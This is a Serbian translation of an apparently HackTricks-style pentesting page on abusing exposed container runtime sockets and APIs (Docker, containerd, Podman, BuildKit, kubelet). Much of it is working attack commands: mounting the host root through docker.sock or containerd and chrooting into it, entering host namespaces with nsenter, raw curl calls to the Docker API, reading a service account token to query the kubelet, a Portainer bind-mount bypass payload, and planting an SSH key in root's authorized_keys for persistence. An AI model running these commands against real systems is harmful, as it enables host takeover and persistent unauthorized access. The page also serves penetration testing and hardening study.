# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>Изложеност API-ја за извршавање и демона

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Pregled

Многа стварна компромитовања контејнера уопште не почињу бекством из простора имена. Почињу приступом контролној равни система за извршавање. Ако радно оптерећење може да комуницира са `dockerd`, `containerd`, CRI-O, Podman-ом или kubelet-ом преко прикључене Unix утичнице или изложеног TCP слушаоца, нападач може да затражи нови контејнер са већим привилегијама, прикључи систем датотека хоста, придружи се просторима имена хоста или преузме осетљиве информације о чвору. У тим случајевима, API система за извршавање представља стварну безбедносну границу, а његово компромитовање је практично исто што и компромитовање хоста.

Зато изложеност утичнице система за извршавање треба документовано обрадити одвојено од заштита језгра. Контејнер са уобичајеним seccomp ограничењима, могућностима и MAC ограничењима и даље може бити на само један API позив од компромитовања хоста ако је у њему прикључен `/var/run/docker.sock` или `/run/containerd/containerd.sock`. Изолација језгра тренутног контејнера може да функционише тачно како је замишљено, док је раван за управљање системом за извршавање и даље потпуно изложена.

## <span class="translation-source-anchor" id="daemon-access-models"></span>Модели приступа демону

Docker Engine традиционално излаже свој привилеговани API преко локалне Unix утичнице на адреси `unix:///var/run/docker.sock`. Историјски је био доступан и даљински преко TCP слушалаца, као што је `tcp://0.0.0.0:2375`, или слушаоца заштићеног TLS-ом на порту `2376`. Даљинско излагање демона без снажног TLS-а и провере аутентичности клијента практично претвара Docker API у удаљени интерфејс са root приступом.

containerd, CRI-O, Podman и kubelet излажу сличне површине високог утицаја. Називи и токови рада се разликују, али логика је иста. Ако интерфејс омогућава позиваоцу да креира радна оптерећења, прикључује путање хоста, преузима акредитиве или мења покренуте контејнере, онда је то привилеговани канал за управљање и треба га тако и третирати.

Веб-кориснички интерфејс за управљање контејнерима може да изложи исту границу и без давања директног приступа локалног налога утичници. На пример, [Portainer issue #493](https://github.com/portainer/portainer/issues/493) је документовао незаштићено ресетовање администраторске лозинке у застарелој верзији 1.11.1. Третирајте локално доступан интерфејс само као траг за проверу: утврдите која је верзија инсталирана и како функционише аутентификација, да ли корисник заиста има администраторска овлашћења и да ли управљана крајња тачка може да креира контејнере са уписивим прикључењем директоријума хоста. [Portainer у документацији наводи](https://docs.portainer.io/admin/environments/add/docker/socket) да управљање преко утичнице захтева приступ Docker утичници; крајња тачка без root привилегија или са ограниченим овлашћењима мења утицај на хост. Немојте само на основу назива процеса, порта или низа верзије закључити да постоји пропуст у аутентификацији или приступ root налогу на хосту.

Уобичајене локалне путање које вреди проверити су:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

Старији или специјализованији стекови могу да излажу и крајње тачке као што су `dockershim.sock`, `frakti.sock` или `rktlet.sock`. Оне су ређе у савременим окружењима, али када наиђете на њих, треба поступати с истим опрезом јер представљају површине за контролу система за извршавање, а не обичне утичнице апликација.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>Проверите еквивалентне облике прикључивања Docker API-ја на проксију за управљање

Upravljački interfejs može da dozvoli kreiranje kontejnera, a da pritom zabrani povezivanje direktorijuma sa hosta. I nizovi `HostConfig.Binds` i objekti `HostConfig.Mounts` mogu da zatraže povezivanje direktorijuma sa hosta preko Docker API-ja. Portainer proksi za kreiranje kontejnera proveravao je `Binds`, ali je propuštao stavke `Mounts` sa `Type: "bind"`. Autentifikovani korisnik koji nije administrator, ali ima dozvolu za kreiranje kontejnera, mogao je da iskoristi alternativno polje uprkos ograničenju povezivanja direktorijuma sa hosta.<sup>[[3]](#references)[[4]](#references)</sup> Relevantni fragment tela zahteva je:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

Ako ranjivi proksi prihvati zahtev, demon montira izvor sa sopstvenim privilegijama; montiranje sa pravom upisa i čitanja može da izloži datoteke sa hosta kontejneru. Ovo je propust u autorizaciji proksija, a ne neautentifikovani pristup Docker demonu. Pri proceni ograničenja proksija za povezivanje direktorijuma sa hosta, testirajte oba oblika API-ja.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>Bezbedan udaljeni pristup

Ako demon mora da bude izložen izvan lokalnog priključka, vezu treba zaštititi pomoću TLS-a, po mogućnosti i uz međusobnu autentifikaciju, tako da demon proverava klijenta, a klijent demon. Stara navika da se Docker demon radi praktičnosti izloži preko nešifrovanog HTTP-a jedna je od najopasnijih grešaka u administraciji kontejnera, jer je površina API-ja dovoljno moćna da direktno kreira privilegovane kontejnere.

Istorijski obrazac Docker konfiguracije izgledao je ovako:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

Na hostovima zasnovanim na systemd-u, komunikacija sa demonom može da se obavlja i preko `fd://`, što znači da proces nasleđuje unapred otvoren priključak od systemd-a, umesto da ga sam neposredno otvara. Važna pouka nije tačna sintaksa, već bezbednosne posledice. Čim demon počne da osluškuje van lokalnog priključka sa strogo ograničenim dozvolama, bezbednost prenosa i autentifikacija klijenata postaju obavezne, a ne opciono dodatno ojačavanje bezbednosti.

## <span class="translation-source-anchor" id="abuse"></span>Злоупотреба

Ako je prisutan priključak izvršnog okruženja, utvrdite koji je, da li postoji kompatibilan klijent i da li je moguć pristup preko sirovog HTTP-a ili gRPC-a:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

Ove komande su korisne jer razlikuju nefunkcionalnu putanju, montiran ali nedostupan priključak i aktivni privilegovani API. Ako klijent uspe, sledeće pitanje je da li API može da pokrene novi kontejner sa povezanim direktorijumom sa hosta ili deljenjem imenskog prostora hosta.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>Kada klijent nije instaliran

Odsustvo programa `docker`, `podman` ili nekog drugog jednostavnog CLI alata ne znači da je priključak bezbedan. Docker Engine koristi HTTP preko Unix priključka, a Podman izlaže i API kompatibilan sa Docker-om i izvorni Libpod API putem komande `podman system service`. To znači da minimalno okruženje koje ima samo `curl` i dalje može biti dovoljno za upravljanje demonom:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

Za izvršavanje PHP koda ograničeno direktivom `open_basedir`, [veze preko Unix priključaka predstavljaju zaseban put](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir) ako PHP proces ima dozvolu operativnog sistema da se poveže.

Ovo je važno tokom posteksploatacije, jer branioci ponekad uklone uobičajene klijentske binarne datoteke, ali ostave montiran upravljački priključak. Na Podman hostovima imajte na umu da se putanja od velike vrednosti razlikuje između rootful i rootless instalacija: `unix:///run/podman/podman.sock` za rootful instance servisa i `unix://$XDG_RUNTIME_DIR/podman/podman.sock` za rootless instance.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>Ceo primer: od Docker soketa do root pristupa hostu

Ako je `docker.sock` dostupan, klasičan način za bekstvo je pokretanje novog kontejnera koji montira korenski sistem datoteka hosta, a zatim izvršavanje komande `chroot` u njega:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

To omogućava direktno izvršavanje komandi sa root privilegijama na hostu preko Docker demona. Uticaj se ne svodi samo na čitanje datoteka. Kada uđe u novi kontejner, napadač može da menja datoteke na hostu, prikupi akreditive, uspostavi trajno prisustvo ili pokrene dodatna radna opterećenja sa visokim privilegijama.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>Ceo primer: od Docker soketa do imenskih prostora hosta

Ako napadač umesto pristupa samo sistemu datoteka želi da uđe u imenske prostore:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Ovim putem se dolazi do hosta tako što se od izvršnog okruženja traži da napravi novi kontejner sa eksplicitnim pristupom imenskim prostorima hosta, umesto da se iskorišćava postojeći kontejner.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Obrazac za održavanje pristupa preko Docker soketa

Kontrola izvršnog okruženja može se koristiti i za održavanje pristupa, a ne samo za jednokratnu ljusku. Uobičajeni obrazac je da se napravi pomoćni kontejner sa montiranom putanjom na hostu, da se u montirani sistem datoteka hosta upišu odobreni podaci za pristup ili skripta za pokretanje, a zatim proveri da li ih host koristi.

Primer izgleda ovako:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

Ista ideja može se primeniti na systemd jedinice, cron fragmente, datoteke za pokretanje aplikacija ili SSH ključeve, u zavisnosti od toga šta operater želi da dokaže. Važno je to što se trajna izmena vrši preko ovlašćenja demona izvršnog okruženja nad sistemom datoteka hosta, a ne pomoću dodatnih privilegija u originalnom kontejneru.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Preusmeravanje preko pomoćnog kontejnera i sirovog Docker API-ja

Kada Docker CLI nije dostupan, isti postupak sa pomoćnim kontejnerom i montiranjem hosta može se izvesti preko HTTP-a putem Unix soketa. Uobičajeni postupak je: proveriti API, napraviti pomoćni kontejner sa vezanim montiranjem hosta, pokrenuti ga, napraviti exec instancu i pokrenuti je.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

Završni `/exec/<id>/start` zahtev zavisi od vraćenog exec ID-ja, ali bezbednosni značaj ne zavisi od tačnog načina sastavljanja JSON-a: pristup sirovom API-ju Docker demona sa root privilegijama dovoljan je da se zatraži pomoćno radno opterećenje sa većim privilegijama.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>Ceo primer: containerd soket

Montirani `containerd` soket obično je podjednako opasan:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Ako je dostupan klijent sličniji Dockeru, `nerdctl` može biti praktičniji od `ctr` jer nudi poznate opcije kao što su `--privileged`, `--pid=host` i `-v`:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

Uticaj je ponovo kompromitovanje hosta. Čak i ako alati specifični za Docker nisu dostupni, drugi API izvršnog okruženja i dalje može da pruži ista administrativna ovlašćenja. Na Kubernetes čvorovima, `crictl` može biti dovoljan i za izviđanje i za interakciju sa kontejnerima jer direktno komunicira sa CRI krajnjom tačkom.

### <span class="translation-source-anchor" id="buildkit-socket"></span>BuildKit soket

Lako je prevideti `buildkitd` jer ga ljudi često smatraju „samo pozadinskim sistemom za izgradnju“, ali taj demon je i dalje privilegovana kontrolna ravan. Dostupan `buildkitd.sock` može napadaču omogućiti da pokreće proizvoljne korake izgradnje, pregleda mogućnosti radnika i koristi lokalne kontekste iz kompromitovanog okruženja, kao i da zatraži opasna ovlašćenja, poput `network.host` ili `security.insecure`, ako je demon podešen da ih dozvoli.

Korisne početne provere su:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

Ako demon prihvata zahteve za izgradnju, proverite da li su dostupna nesigurna ovlašćenja:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

Tačan uticaj zavisi od konfiguracije demona, ali BuildKit servis sa root privilegijama i permisivnim ovlašćenjima nije bezazlen alat za programere. Tretirajte ga kao još jednu administrativnu površinu visokog značaja, naročito na CI izvršiocima i deljenim čvorovima za izgradnju.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>Kubelet API preko TCP-a

Kubelet nije izvršno okruženje za kontejnere, ali je i dalje deo upravljačkog sloja čvora i često se razmatra u okviru iste granice poverenja. Ako je bezbedni port kubeleta `10250` dostupan iz radnog opterećenja ili su izloženi akreditivi čvora, kubeconfig datoteke ili prava proksija, napadač može da izlista podove, preuzme evidencije, ili izvršava komande u kontejnerima na samom čvoru, a da pritom uopšte ne prolazi kroz prijemnu putanju Kubernetes API servera.

Počnite jednostavnim otkrivanjem:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

Ako kubelet ili putanja proksija API servera odobrava `exec`, klijent koji podržava WebSocket može to da iskoristi za izvršavanje koda u drugim kontejnerima na čvoru. Zato je i `nodes/proxy` sa dozvolom samo za `get` opasniji nego što deluje: zahtev i dalje može da dođe do kubelet krajnjih tačaka koje izvršavaju komande, a te direktne interakcije sa kubeletom ne pojavljuju se u uobičajenim Kubernetes evidencijama nadzora.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Provere

Cilj ovih provera je da se utvrdi da li kontejner može da pristupi nekom upravljačkom sloju koji je trebalo da ostane izvan granice poverenja.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

Šta je ovde zanimljivo:

- Priključena utičnica izvršnog okruženja obično predstavlja direktnu mogućnost administrativnog upravljanja, a ne puko otkrivanje informacija.
- TCP port koji osluškuje na `2375` bez TLS-a treba smatrati uslovom za daljinsko kompromitovanje.
- Promenljive okruženja kao što je `DOCKER_HOST` često otkrivaju da je radno opterećenje namerno osmišljeno da komunicira sa izvršnim okruženjem na hostu.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Podrazumevane postavke okruženja izvršavanja

| Okruženje izvršavanja / platforma | Podrazumevano stanje | Подразумевано понашање | Често ручно ублажавање |
| --- | --- | --- | --- |
| Docker Engine | Podrazumevano koristi lokalnu Unix utičnicu | `dockerd` osluškuje na lokalnoj utičnici, a demon je obično pokrenut sa root privilegijama | priključivanje `/var/run/docker.sock`, izlaganje `tcp://...:2375`, slab ili nedostajući TLS na `2376` |
| Podman | Podrazumevano CLI bez demona | Za uobičajenu lokalnu upotrebu nije potreban dugotrajni privilegovani demon; API soketi ipak mogu biti izloženi kada je omogućena opcija `podman system service` | izlaganje `podman.sock`, široka dostupnost servisa, rootful upotreba API-ja |
| containerd | Lokalni privilegovani soket | Administrativni API izložen preko lokalnog soketa, koji obično koriste alati višeg nivoa | montiranje `containerd.sock`, širok pristup pomoću `ctr` ili `nerdctl`, izlaganje privilegovanih prostora imena |
| CRI-O | Lokalni privilegovani soket | CRI krajnja tačka namenjena je pouzdanim komponentama na samom čvoru | montiranje `crio.sock`, izlaganje CRI krajnje tačke nepouzdanim radnim opterećenjima |
| Kubernetes kubelet | Upravljački API na samom čvoru | Kubelet ne bi trebalo da bude široko dostupan iz Podova; pristup može otkriti stanje podova, akreditive i mogućnosti izvršavanja, u zavisnosti od autentifikacije i autorizacije | montiranje kubelet soketa ili sertifikata, slaba autentifikacija kubeleta, umrežavanje hosta uz dostupan kubelet krajnji endpoint |



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Eksploatacija containerd soketa, 1. deo](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Rizici zaobilaženja Kubernetes API servera](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Bezbednosno obaveštenje Portainer-a — zaobilaženje ograničenja bind-mount-a pomoću HostConfig.Mounts](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist — bezbednost virtuelizacije: slučajevi ransomware napada na ESXi i Proxmox](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
